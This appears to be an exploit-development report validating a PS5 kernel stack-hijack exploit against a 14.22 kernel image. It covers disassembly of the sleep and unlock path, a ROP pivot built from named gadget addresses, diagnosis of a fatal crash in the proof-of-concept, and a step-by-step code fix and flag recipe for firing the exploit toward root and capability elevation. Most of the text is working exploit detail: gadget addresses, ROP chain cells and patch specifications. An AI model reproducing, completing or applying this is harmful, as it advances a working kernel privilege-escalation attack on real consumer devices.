# POST-UNLOCK HIJACK (AltExec #1) — static validation vs kernel.elf (14.22)

**Scope:** PS5 14.00 cap-62+root kstack-hijack survival. Validate approach #1 (POST-UNLOCK HIJACK:
leave `[S+0x30]=0x80e472c7` intact so the thread unwinds naturally through `thread_unlock`, and hijack
the LATER RA cell `[S+0xa0]=0x8094c6a2` so the body runs post-unlock). Target: `14.22/kernel.elf`
(base `0xffffffff80210000`). Probe: `galberik-userland/document/en/ps5/src/poc/dce_cap62.js`.
All VAs below are STATIC; running = static + SLIDE.

---

## Verdict

**STRATEGY CORRECT, IMPLEMENTATION NOT READY — one FATAL bug.** `NEEDS-FIX`.

- **Part 1 (the mechanism): CONFIRMED.** The natural select-sleep unwind releases the tdq spin-mutex
  AND restores IF *before* control reaches `0x8094c6a2`. `[S+0xa0]=0x8094c6a2` is a genuine
  IF=1 / no-lock / `r13=curthread` kernel context — the safe body-exec point. POST-UNLOCK is the
  correct fix for the REJOIN-EXACT crash.
- **Part 2 (why REJOINEX died): CONFIRMED.** Hijacking `[S+0x30]=0x80e472c7` runs the body inside the
  resume→`thread_unlock` window where **IF=0 and the tdq spin-mutex is still HELD**. Any fault / lock /
  long run there is an unrecoverable hard-lock. This is the REJOIN-EXACT crash cause.
- **Part 3 (the implementation): FATAL BUG FOUND.** The `MINPOST`/`POSTUNLOCK` literal-C pivot
  overwrites `[S+0xa8]` with `C`, but `[S+0xa8]` is **`[rbp-0x50]` of `kern_select` — a LIVE local
  (the per-fd selops ops-table pointer) that the post-sleep cleanup dereferences and INDIRECT-CALLs**.
  The body never restores it. As coded, `MINPOST`/`POSTUNLOCK` will crash at the cleanup `call r12`
  (or its CFI sanity sink) — a NEW crash, distinct from the REJOINEX lock-held crash, and never yet
  observed because both flags have always been `false`.

---

## Part 1 — natural unwind releases lock + restores IF before 0x8094c6a2  (CONFIRMED)

### 1a. The function at `0x80e47100` (sleepq_wait_sig) and its frame

```
0x80e47100  push rbp ; mov rbp,rsp
0x80e47104  push r14
0x80e47106  push rbx
0x80e47107  call 0x80e47180        ; -> RA pushed = 0x80e4710c  == [S+0x80]
0x80e4710c  mov ebx,eax            ; teardown entry (td_flags cleanup: clear TDF_SINTR 0x08, test TDF 0x80 -> td+0x250)
...
0x80e4715a  add rdi,0x18           ; rdi = td + 0x18  (thread_lock / assigned spin mtx)
0x80e4715e  call 0xffffffff806d03f0 ; __mtx_unlock_spin  == thread_unlock   <<< LOCK RELEASE POINT
0x80e47163  test ebx,ebx ; cmovnz r14d,ebx ; mov eax,r14d
0x80e4716c  pop rbx
0x80e4716d  pop r14
0x80e4716f  pop rbp
0x80e47170  ret                     ; pops RA at [S+0xa0] -> 0x8094c6a2   <<< RETURN INTO kern_select
```

### 1b. `__mtx_unlock_spin` @ `0x806d03f0` — (a) releases td_lock, (b) tail-calls spinlock_exit

```
0x806d03f0  push rbp..push rbx ; mov rax,gs:[0]
0x806d0404  cmp word [rax+0x114],0 ; jnz 0x806d044a   ; (nest guard)
0x806d040e  test byte [rdi-0x10],0x40 ...              ; mtx lock_object.lo_flags
0x806d0418  mov eax,[rdi-0x0c] ; test eax ; jz 0x806d0426 ; (recurse? dec and return)
0x806d0426  ... check ; jnz ...
0x806d0436  mov qword [rdi],0x04       ; *(mtx_lock) = MTX_UNOWNED  => td_lock RELEASED   (a) ✓
0x806d043d  pop rbx..pop rbp
0x806d0445  jmp 0xffffffff80c1cf80     ; TAIL-CALL spinlock_exit
```

### 1c. `spinlock_exit` @ `0x80c1cf80` — restores IF via popfq

```
0x80c1cf86  mov rbx,gs:[0]
0x80c1cf8f  call 0x808aead0            ; (critical bookkeeping)
0x80c1cf94  mov rax,[rbx+0x488]        ; rax = saved rflags (md_saved_flags, captured at spinlock_enter w/ IF=1)
0x80c1cf9b  dec dword [rbx+0x480]      ; md_spinlock_count--
0x80c1cfa1  jnz 0x80c1cfa5            ; only on the outermost release:
0x80c1cfa3  push rax ; popfq           ; <<< RESTORE RFLAGS => IF=1   (b) ✓
0x80c1cfa5  add rsp,8 ; pop rbx ; pop rbp ; ret
```

The select() syscall entered from userland with IF=1, so `md_saved_flags` has IF set; `popfq`
restores IF=1. **(a) and (b) CONFIRMED.**

### 1d. Context at 0x8094c6a2 (kern_select / seltdwait prologue, `0x8094c500`)

```
0x8094c500  push rbp ; mov rbp,rsp
0x8094c504  push r15 ; push r14 ; push r13 ; push r12 ; push rbx ; sub rsp,0x28
0x8094c511  mov r13, gs:[0]          ; r13 = curthread  ✓ (preserved across the sleep by [S+0x60] save/restore)
...
0x8094c69d  call 0xffffffff80e47100  ; call sleepq_wait_sig ; RA 0x8094c6a2 pushed  == [S+0xa0]
0x8094c6a2  mov [rbp-0x2c], eax      ; <<< POST-UNLOCK landing: IF=1, no lock, r13=curthread, rbp=kern_select frame
```

**Part 1 result:** by the time `ret @0x80e47170` returns to `0x8094c6a2`, the mutex is UNOWNED and
IF=1. `0x8094c6a2` is an ordinary sleepable kernel context — the correct safe body-exec point.

---

## Part 2 — the `[S+0x30]` hijack runs IF=0 / lock-HELD  (CONFIRMED; explains REJOIN-EXACT crash)

On resume, cpu_switch/mi_switch restores the parked thread holding its tdq spin-mutex with IF=0
(standard ULE: `thread_lock(td)` is held across `mi_switch` and released only by the later
`thread_unlock`). The saved resume-RA is `[S+0x30]=0x80e472c7`. The **first** lock-release on the
natural path is `thread_unlock @0x80e4715e`. Therefore **every instruction from the resume point
`0x80e472c7` up to `0x80e4715e` executes with IF=0 and the tdq spin-mutex HELD:**

| VA range | code | ctx |
|---|---|---|
| `0x80e472c7` | `jmp 0x80e473bd` | IF=0, lock held |
| `0x80e473bd–0x80e473ce` | epilogue: `add rsp,0x18 ; pop rbx,r12,r13,r14,r15,rbp ; ret`→`[S+0x80]=0x80e4710c` | IF=0, lock held |
| `0x80e4710c–0x80e4715c` | sleepq_wait_sig td_flags cleanup (gs reads, td_flags RMW, branches) | IF=0, lock held |
| `0x80e4715e` | `call __mtx_unlock_spin` | **lock released here** |

A body pivoted in at `[S+0x30]` (REJOINEX, RESUMEONLY, MINBODY, and the full ROOT body) therefore
runs ENTIRELY inside this IF=0/lock-held window. Any of: a page-fault on a stale/garbage pointer
(e.g. GPU-stale frame read), acquiring any lock, or simply holding the scheduler spin-mutex long
enough that another CPU spins on it → unrecoverable hard-lock. This matches the observed
**REJOIN-EXACT crash** and the "hijacked frame `[S..S+0x28]` zeroed, delayed hard-lock" symptom:
the body ran with the sched lock held and detonated shortly after.

**Part 2 result:** `[S+0x30]` hijack is fundamentally unsafe; POST-UNLOCK is the correct remedy.

---

## Part 3 — POSTUNLOCK/MINPOST implementation review  (FATAL BUG)

### 3a. The plant retarget is CORRECT

`poc_run2` (dce_cap62.js ~632–698):
- `roff = 0x3558` → `roffVA = Sval + 0xa0` = `[S+0xa0]`, `roffTarget = P + 0x3558`. ✓
- `if (roffTarget !== null) c.push(st(CMDW + 0x10n, roffTarget));` retargets the ENTRY-plant DMA
  write from `P+WOFF+0x30` to `P+0x3558` = `[S+0xa0]`. ✓ `[S+0x30]` is left pristine (=`0x80e472c7`)
  so the natural unwind runs. ✓
- `ROFF_MAGIC`→`roffVA`, `ROFFM1_MAGIC`→`roffVA-0x60`, `C_MAGIC`→`Cval=Sval-0x400` all patched. ✓

### 3b. The ENTRY pivot and body are internally consistent — BUT clobber a live cell

ENTRY array (dce_cap62.js ~432–448): `MINPOST`/`POSTUNLOCK` fall through to the **default literal-C
pivot** `[ g(G_POPRSP), C_MAGIC ]`, written by CMDW (`ENTRY.length*8 = 16` bytes) to
`[S+0xa0]` and `[S+0xa8]`. Gadgets verified: `G_POPRSP=0x8049974a` = `pop rsp ; ret`;
`GST=0x58ea87` = `mov [rax+0x60],rcx ; ret`; `GPC=0x4993ba` = `pop rcx ; ret`;
`G_POPRAX=0x498da9` = `pop rax ; ret`.

Natural `ret @0x80e47170` pops `[S+0xa0]=G_POPRSP`→rip, rsp→`[S+0xa8]`; `pop rsp` consumes
`[S+0xa8]=C`→rsp; `ret`→`[C]=BODY[0]`, rsp=C+8. Pivot works.

MINPOST body (dce_cap62.js ~461–464) then:
```
G_POPRAX, ROFFM1_MAGIC(=S+0xa0-0x60), GPC, g(RA_SELTDWAIT=0x8094c6a2), GST  ; *(S+0xa0)=0x8094c6a2+slide
G_POPRAX, 0                                                                  ; eax=0 (clean select result)
G_POPRSP, ROFF_MAGIC(=S+0xa0)                                                ; rsp=S+0xa0 ; ret->0x8094c6a2
```
It restores `[S+0xa0]` and returns to `0x8094c6a2` with `rsp=[S+0xa8]`, rbp=kern_select frame,
r12/r13 pristine (restored by the natural epilogue `0x80e473bd` from `[S+0x58]`/`[S+0x60]`).
**It never restores `[S+0xa8]`, which still holds `C`.**

### 3c. Why `[S+0xa8]` is live — frame geometry (THE BUG)

kern_select pushes rbp,r15,r14,r13,r12,rbx then `sub rsp,0x28`, so at the `call 0x80e47100`
site `rsp = rbp - 0x50`; the call pushes the RA at `rbp-0x58`. That pushed RA IS `[S+0xa0]`
(context-confirmed), hence:

```
rbp(kern_select) = [S+0xa0] + 0x58 = S + 0xf8
[S+0xa8] = rbp - 0x50          <-- the pivot's 2nd cell == kern_select local [rbp-0x50]
[S+0xb8] = rbp - 0x40
```

`[rbp-0x50]` is written BEFORE the sleep and read AFTER it:
```
0x8094c561  movzx eax,[r14+0x0b] ; and eax,0x0f
0x8094c570  mov  r15,[0x827a8b30 + rax*8]    ; r15 = per-fd selops ops-vector (table @0x827a8b30)
0x8094c5b4  mov  [rbp-0x50], r15              ; stash it   (== [S+0xa8])
...
0x8094c6f3  mov  rdi,[rbp-0x40] ; cmp rdi,0xffffffff837788f8 ; jz 0x8094c725   ; skip-if-sentinel
0x8094c703  mov  rax,[rbp-0x50]              ; rax = selops ptr  (= C in POSTUNLOCK!)
0x8094c707  mov  r12,[rax+0x20]              ; r12 = ops->[0x20]  (a function pointer)
0x8094c70b  lea  rax,[0x80473070] ; sub rax,r12 ; ror rax,3 ; cmp rax,0xa
0x8094c71d  jnbe 0x8094c767                  ; CFI/range sanity -> sink 0x80658740, then STILL `call r12`
0x8094c71f  mov  rsi,r15 ; call r12          ; INDIRECT CALL through ops->[0x20]
```

The ops-table entries at `0x827a8b30` are kernel pointers (`0xffffffff81d0a2a8`, `0xffffffff81d0a270`,
`0xffffffff82e407f0`, …) — the legitimate `[S+0xa8]` values. In POSTUNLOCK/MINPOST, `[rbp-0x50]=C`
(a kstack VA = `S-0x400`), so `mov r12,[C+0x20]` reads `BODY[4] = GST gadget VA`, the range check
fails (`jnbe` taken → sink `0x80658740`), and control still reaches `call r12` on a bogus pointer.
**Either the CFI sink or the wild `call r12` crashes the console.**

Reachability of `0x8094c703` is data-dependent on the `jz 0x8094c701` (sentinel `0x837788f8`).
For a real `select()` on a pipe (the PIPEPARK park), the per-thread selops pointer is NOT the shared
sentinel, so the branch is NOT taken and `0x8094c703` IS reached — the bug fires.

### 3d. No other mode is affected

The `[S+0x30]`-pivot modes (REJOINEX/RESUMEONLY/MINBODY/ROOT) clobber `[S+0x30]/[S+0x38]/[S+0x50]/
[S+0x58]` and already restore `[S+0x50]/[S+0x58]`; they never touch `[S+0xa8]`. The `[S+0xa8]`
clobber is UNIQUE to the POSTUNLOCK/MINPOST pivot placement.

---

## Deliverables

### (a) CONFIRM / REFUTE

- POST-UNLOCK is the **CORRECT survival strategy**: Parts 1 & 2 prove the lock-held window is the
  REJOINEX killer and that `0x8094c6a2` is a clean post-unlock context. **CONFIRMED.**
- The **current POSTUNLOCK/MINPOST plant is NOT ready to fire**: the literal-C pivot clobbers the
  live `kern_select` local `[rbp-0x50]` (`[S+0xa8]`) and the body never restores it → cleanup-path
  indirect-call crash. **REFUTE "ready".** (Strategy sound; code has a fatal, fixable gap.)

### (b) Mode-flag recipe for the first survival test (MINPOST = post-unlock + clean-return, NO elevation)

Apply the (c) fix FIRST, then set in dce_cap62.js (~37–57):
```
TERMTEST   = true    (unchanged)
FORCELEAK  = true    (unchanged — re-leak slide; two-pass: LEAK then FIRE)
REJOINEX   = false   (flip OFF)
MINPOST    = true    (flip ON)
POSTUNLOCK = false   (full-elevation variant: test only AFTER MINPOST survives)
NOHIJACK=CLOBTEST=NULLBODY=RESUMEONLY=SFREAD=MINBODY=NOWAKE=SFWRITES = false
```
`DOFIRE` auto-arms once the slide is banked (`DOFIRE = SLIDE!==0n && !PCBLAND`); MINPOST ignores
`CAP62_ON` (no ucred write). First page LEAKs + banks K; reload FIREs.

### (c) Required code fix BEFORE firing (I must not edit the probe — spec for Main)

Restore the pristine `[S+0xa8]` the same proven way `[S+0x50]/[S+0x58]` are restored. Two edits:

1. **Body (MINPOST and POSTUNLOCK branches):** add ONE 5-cell GST that writes `[S+0xa8]` back to
   its saved selops pointer, BEFORE the final `G_POPRSP, ROFF_MAGIC` re-park cell:
   ```
   g(G_POPRAX), SPA8M1_MAGIC, g(GPC), SPA8_MAGIC, g(GST),   // rax=(S+0xa8)-0x60=S+0x48 ; *(S+0xa8)=pristine selops
   ```
   with new placeholders `const SPA8_MAGIC = 0xA8A8...n; const SPA8M1_MAGIC = 0xA848...n;`.

2. **`poc_run2` restore scan (~654–676):** patch them from THIS reclaim's GPU-read frame —
   `[S+0xa8]` = page-off `0x34b8+0xa8 = 0x3560`:
   ```
   else if (v === SPA8_MAGIC)   restore_pairs.push([off, bb(0x3560)]);                 // pristine selops ptr
   else if (v === SPA8M1_MAGIC) restore_pairs.push([off, (Sval + 0x48n) & MASK]);      // GST base = S+0x48
   ```
   and add `[S+0xa8]` to the POSTUNLOCK beacon as a pre-fire self-check: it MUST read a kernel .data
   pointer (`0xffffffff81d0xxxx`/`0xffffffff82xxxxxx` + slide), NOT 0 and NOT a kstack VA. If it
   reads stale/garbage, do NOT fire.

   **Fallback if `DST[0x3560]` reads unreliably** (upper-frame GPU staleness): instead force-skip the
   cleanup by writing the sentinel into `[S+0xb8]=[rbp-0x40]` (page-off `0x3570`): add body cells
   `g(G_POPRAX), SPB8M1(=S+0xb8-0x60=S+0x58), g(GPC), g(0xffffffff837788f8n), g(GST)` so the
   `jz 0x8094c701` is taken and `0x8094c703` is never reached. Cost: the per-fire selfd is leaked
   (one small leak per fire — survivable). Prefer the pristine-restore; use skip only if the beacon
   shows `[S+0xa8]` is not readable.

### (d) Predicted outcome

- **WITHOUT the fix:** MINPOST reaches `0x8094c6a2` fine (the hard post-unlock part works), then
  `kern_select` cleanup derefs `[rbp-0x50]=C` and the console dies at the CFI sink `0x80658740`
  or the wild `call r12` — a NEW, cleanup-path crash, DISTINCT from the REJOINEX lock-held crash
  (the thread will have woken; death is delayed to the cleanup, not the switch window).
- **WITH the fix:** MINPOST should SURVIVE — post-unlock context is clean (IF=1, no lock, r13=TD),
  `[S+0xa0]` restored to `0x8094c6a2`, `[S+0xa8]` restored to the real selops pointer, r12/r13/rbp
  pristine, rsp correct for the eventual kern_select epilogue. If MINPOST survives, enable
  POSTUNLOCK (same pivot + fix, add the cap-62/authid/root GST block) for the full elevated fire.

---

## Caveats

- All VAs static; every running address = static + SLIDE. The body's `g()` slide-adjusts gadget/RA
  constants (incl. `RA_SELTDWAIT`), `0` stays `0`. Verified correct.
- `[S+0xa8]`-as-`[rbp-0x50]` rests on `rbp(kern_select)=S+0xf8`, derived from `[S+0xa0]=[rbp-0x58]`
  (the `call 0x80e47100` push) + the fixed-size frame (no unbalanced rsp between `sub rsp,0x28` and
  the call). Solid for compiler-emitted code.
- Whether `0x8094c703` is reached is select-argument dependent (`jz 0x8094c701` sentinel). Proven
  reachable for a normal pipe select; the fix removes the dependence either way.
- `[S+0x30]=0x80e472c7` pristineness is required for the natural unwind but NOT checked by the clean
  gate (gate checks `[S]` and `[S+0x80]`). It is structurally present on a genuine parked frame; the
  beacon already prints `[S+0x30]` vs `want`. Low risk; consider adding it to the gate.

## Next step

Apply the (c) body+poc_run2 `[S+0xa8]` pristine-restore (with the `DST[0x3560]` pre-fire beacon
check), set the (b) MINPOST recipe, and fire the two-pass LEAK→FIRE. A clean WebProcess survival
with the thread re-parked confirms POST-UNLOCK; then add elevation via POSTUNLOCK.
